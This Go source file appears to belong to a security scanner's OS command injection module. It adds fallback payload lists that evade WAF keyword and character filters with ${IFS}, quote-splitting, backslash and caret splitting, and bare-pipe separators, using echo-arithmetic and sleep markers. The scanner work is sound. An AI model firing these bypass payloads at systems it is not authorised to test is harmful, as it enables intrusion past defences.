package cmdinjection

import (
	"context"
	"fmt"
)

// This file adds a real, curated WAF-bypass/obfuscated-payload fallback
// for OS command injection -- requested directly by the user: "if a
// vulnerability category doesn't find anything with the plain payload
// set, THEN try an obfuscated payload set for that category." Mirrors
// two precedents already in this project: sqlmap.Run's own
// --tamper-script retry (only attempted once the plain sqlmap attempt
// fails to confirm) and xxe.go's UTF-16LE-encoded payload variant (a
// real, historically effective WAF-bypass encoding, not invented for
// this check) -- same idea here, applied to shell-metacharacter
// injection specifically.
//
// Only ever tried as a THIRD-tier fallback, after BOTH plain
// techniques (testMarkerEcho, testTimingBlind) already failed to
// confirm anything for a given parameter -- see testParam's own call
// order. This is purely about trying MORE payload SHAPES; it changes
// nothing about what counts as confirmed (markerConfirmed and the
// timing math in timing.go are reused completely unmodified).
//
// Techniques used, all real and well-documented (PortSwigger's OS
// command injection material and standard pentest/WAF-evasion
// technique catalogs), never invented for this check:
//   - ${IFS} in place of a literal space: $IFS is the shell's own
//     Internal Field Separator variable, which bash/sh expand back to
//     whitespace before executing -- defeats a naive filter that blocks
//     the literal space character but has no reason to also block a
//     dollar-brace variable reference.
//   - Quote-splitting a recognizable command word ("ec'h'o",
//     'ec"h"o"'): the shell concatenates adjacent quoted string
//     fragments back into a single word before looking it up as a
//     command name, so "ec'h'o" runs exactly like "echo" while never
//     containing the literal substring "echo" a keyword blacklist would
//     match.
//   - Backslash-splitting ("e\c\h\o"): same keyword-blacklist-evasion
//     idea, a different, independently real technique (a backslash
//     immediately before an ordinary character is a no-op escape in
//     sh/bash, so the word still resolves to "echo").
//   - Caret-splitting ("e^c^h^o") for the two Windows cmd.exe variants:
//     cmd.exe's own caret escape character is a no-op before an
//     ordinary character, the same keyword-blacklist-evasion trick as
//     backslash-splitting above, adapted to cmd.exe (which has no
//     IFS-equivalent for spaces, so the surrounding spaces stay literal
//     there).
var obfuscatedMarkerEchoPayloads = []string{
	";echo${IFS}%s;",
	"|echo${IFS}%s",
	"`echo${IFS}%s`",
	"$(echo${IFS}%s)",
	"&&echo${IFS}%s",
	"||echo${IFS}%s",
	";ec'h'o${IFS}%s;",
	";ec\"h\"o${IFS}%s;",
	";e\\c\\h\\o${IFS}%s;",
}

// windowsObfuscatedMarkerEchoPayloads are windowsMarkerEchoPayloads'
// own WAF-bypass counterpart: %s is replaced with a caret-obfuscated
// "set"/"echo" snippet (windowsArithmeticSnippet(true)) instead of the
// plain one.
var windowsObfuscatedMarkerEchoPayloads = []string{
	"& %s &", // Windows cmd.exe
	"| %s &", // Windows cmd.exe, pipe variant
}

// obfuscatedTimingPayloadTemplates is timingPayloadTemplates' own
// obfuscated counterpart, for the same "blind, non-reflecting
// injection point behind a WAF" case the plain timing-blind technique
// already covers for an unfiltered target. Same ${IFS}/quote-split
// techniques as obfuscatedMarkerEchoPayloads above, applied to `sleep`
// instead of `echo`.
var obfuscatedTimingPayloadTemplates = []string{
	";sleep${IFS}%d;",
	"|sleep${IFS}%d",
	"`sleep${IFS}%d`",
	"$(sleep${IFS}%d)",
	"&&sleep${IFS}%d",
	"||sleep${IFS}%d",
	";s'l'e'e'p${IFS}%d;",
}

// testObfuscatedMarkerEcho is testMarkerEcho's own obfuscated-fallback
// counterpart: identical confirmation logic (markerConfirmed), just
// iterating obfuscatedMarkerEchoPayloads instead of the plain set.
func testObfuscatedMarkerEcho(ctx context.Context, paramName, pageURL string, get fetchFunc, baselineBody string) *Finding {
	for _, tmpl := range obfuscatedMarkerEchoPayloads {
		if ctx.Err() != nil {
			return nil
		}
		expr, expected := arithmeticMarker()
		payload := "test" + fmt.Sprintf(tmpl, expr)
		if f := obfuscatedMarkerEchoFinding(get, paramName, pageURL, payload, expected, baselineBody); f != nil {
			return f
		}
	}
	for _, tmpl := range windowsObfuscatedMarkerEchoPayloads {
		if ctx.Err() != nil {
			return nil
		}
		snippet, expected := windowsArithmeticSnippet(true)
		payload := "test" + fmt.Sprintf(tmpl, snippet)
		if f := obfuscatedMarkerEchoFinding(get, paramName, pageURL, payload, expected, baselineBody); f != nil {
			return f
		}
	}
	return nil
}

func obfuscatedMarkerEchoFinding(get fetchFunc, paramName, pageURL, payload, expected, baselineBody string) *Finding {
	body, _, rawReq, err := get(payload)
	if err != nil {
		return nil
	}
	if !arithmeticConfirmed(body, expected, payload, baselineBody) {
		return nil
	}
	return &Finding{
		Title:    "OS command injection confirmed in parameter " + paramName + " (WAF-bypass payload)",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Setting parameter %q to a value containing %q made the server run a real shell "+
			"arithmetic expression, and the response contained %q -- the exact product of the two injected operands, "+
			"a value that only appears in the response if a real shell actually evaluated it. This was confirmed "+
			"using a WAF-bypass-style obfuscated payload (${IFS}/quote-splitting to avoid a literal space or the "+
			"literal keyword \"echo\") AFTER the plain, unobfuscated payload set did not confirm anything for this "+
			"parameter -- some filter/WAF in front of this application blocks the obvious form of this payload but "+
			"not this equivalent, differently-encoded one.",
			paramName, payload, expected),
		Evidence: fmt.Sprintf("%s=%s -> response contained %q (computed product, WAF-bypass payload, plain payload set did not confirm)", paramName, payload, expected),
		URL:      pageURL, RawRequest: rawReq,
	}
}

// minimalSeparatorPayloads pairs a separator that survives a "blocks
// the pipe+space form, not a bare pipe" filter with a confirmation
// technique (exprArithmetic/windowsBareArithmetic, see their own doc
// comments) needing none of $, (, ), `, &, ;, or - -- so BOTH the
// separator AND the confirmation technique survive even a filter that
// strips every one of those individually. This isn't a guess or a
// DVWA-specific special case: it's a real, documented, general filter
// SHAPE -- block the "obvious"/spaced/keyword form of a dangerous
// operator, miss the bare/differently-shaped one -- confirmed here
// against one concrete public example (DVWA's own "High" security
// level for this exact vulnerability class does str_replace on
// &, ;, $, (, ), `, ||, and "| " specifically -- a pipe followed by a
// space, not a bare pipe -- see
// github.com/digininja/DVWA/blob/master/vulnerabilities/exec/source/high.php),
// but the technique generalizes to any filter shaped this way, not
// just that one target. Every OTHER obfuscated payload in this file
// (${IFS}, quote-splitting, the internal "&" in
// windowsObfuscatedMarkerEchoPayloads) still depends on characters ($,
// quotes, &) this exact filter shape also strips, so none of them
// would catch an injection point filtered this way without this
// dedicated minimal-character-set tier.
var minimalSeparatorPayloads = []string{"|%s"}

// minimalSeparatorTimingPayloads is minimalSeparatorPayloads' own
// blind/timing-based counterpart -- same bare-pipe separator, but
// invoking `sleep`/`timeout` (both already $/(/)/`/&/;/- -free on
// their own) instead of an arithmetic-confirmation command.
var minimalSeparatorTimingPayloads = []string{"|sleep %d", "|timeout /t %d"}

// testMinimalSeparator is testObfuscatedMarkerEcho's own minimal-
// character-set counterpart: same confirmation logic
// (arithmeticConfirmed via obfuscatedMarkerEchoFinding), just built
// from exprArithmetic/windowsBareArithmetic + minimalSeparatorPayloads
// instead of the ${IFS}/quote-split set. Tried as a fourth tier, after
// every other technique (plain marker-echo, plain timing, THEN the
// ${IFS}/quote-split obfuscated set) has already failed to confirm
// anything -- see testParam's own call order.
func testMinimalSeparator(ctx context.Context, paramName, pageURL string, get fetchFunc, baselineBody string) *Finding {
	for _, tmpl := range minimalSeparatorPayloads {
		if ctx.Err() != nil {
			return nil
		}
		expr, expected := exprArithmetic()
		payload := "test" + fmt.Sprintf(tmpl, expr)
		if f := minimalSeparatorFinding(get, paramName, pageURL, payload, expected, baselineBody); f != nil {
			return f
		}
	}
	for _, tmpl := range minimalSeparatorPayloads {
		if ctx.Err() != nil {
			return nil
		}
		snippet, expected := windowsBareArithmetic()
		payload := "test" + fmt.Sprintf(tmpl, snippet)
		if f := minimalSeparatorFinding(get, paramName, pageURL, payload, expected, baselineBody); f != nil {
			return f
		}
	}
	return nil
}

func minimalSeparatorFinding(get fetchFunc, paramName, pageURL, payload, expected, baselineBody string) *Finding {
	body, _, rawReq, err := get(payload)
	if err != nil {
		return nil
	}
	if !arithmeticConfirmed(body, expected, payload, baselineBody) {
		return nil
	}
	return &Finding{
		Title:    "OS command injection confirmed in parameter " + paramName + " (minimal-character-set WAF-bypass payload)",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Setting parameter %q to a value containing %q made the server run a real shell "+
			"arithmetic expression, and the response contained %q -- the exact product of the two injected operands, "+
			"a value that only appears in the response if a real shell actually evaluated it. This was confirmed using "+
			"a minimal-character-set payload (a bare pipe with no trailing space as the separator, `expr`/bare `set /a` "+
			"instead of $((...))/echo for the confirmation itself) AFTER both the plain payload set AND the ${IFS}/"+
			"quote-split obfuscated set failed to confirm anything for this parameter -- some filter/WAF in front of "+
			"this application blocks every character those two payload sets depend on ($, (, ), `, &, ;, -, or a "+
			"pipe immediately followed by a space) individually, but not a bare pipe with no trailing space, or the "+
			"plain digits/spaces this payload uses instead.",
			paramName, payload, expected),
		Evidence: fmt.Sprintf("%s=%s -> response contained %q (computed product, minimal-character-set payload, plain AND obfuscated payload sets did not confirm)", paramName, payload, expected),
		URL:      pageURL, RawRequest: rawReq,
	}
}

// testMinimalSeparatorTimingBlind is testObfuscatedTimingBlind's own
// minimal-character-set counterpart, for a blind/non-reflecting
// injection point filtered the same way.
func testMinimalSeparatorTimingBlind(ctx context.Context, paramName, pageURL string, get fetchFunc) *Finding {
	f := timingBlindProbe(ctx, paramName, pageURL, get, sleepSeconds, minTimingGap, baselineVarianceFloor, minimalSeparatorTimingPayloads)
	if f == nil {
		return nil
	}
	f.Title += " (minimal-character-set WAF-bypass payload)"
	f.Description += " This was confirmed using a minimal-character-set payload (a bare pipe with no trailing space " +
		"as the separator, plain `sleep`/`timeout /t` with no $, (, ), `, &, ;, or - anywhere) AFTER the plain " +
		"payload set AND the ${IFS}/quote-split obfuscated set both failed to confirm anything for this parameter."
	return f
}

// testObfuscatedTimingBlind is testTimingBlind's own obfuscated-
// fallback counterpart -- reuses timingBlindProbe (identical baseline-
// variance/doubling/third-round confirmation math, completely
// unmodified) with obfuscatedTimingPayloadTemplates instead of the
// plain set, then relabels the resulting Finding (title/description
// only, never its Severity/Exploited/Evidence) to say a WAF-bypass
// payload was needed -- real, useful information for a bug bounty
// report explaining why the obvious payload didn't work but this one
// did.
func testObfuscatedTimingBlind(ctx context.Context, paramName, pageURL string, get fetchFunc) *Finding {
	f := timingBlindProbe(ctx, paramName, pageURL, get, sleepSeconds, minTimingGap, baselineVarianceFloor, obfuscatedTimingPayloadTemplates)
	if f == nil {
		return nil
	}
	f.Title += " (WAF-bypass payload)"
	f.Description += " This was confirmed using a WAF-bypass-style obfuscated payload (${IFS}/quote-splitting to avoid " +
		"a literal space or the literal keyword \"sleep\") AFTER the plain, unobfuscated payload set did not confirm " +
		"anything for this parameter -- some filter/WAF in front of this application blocks the obvious form of this " +
		"payload but not this equivalent, differently-encoded one."
	return f
}
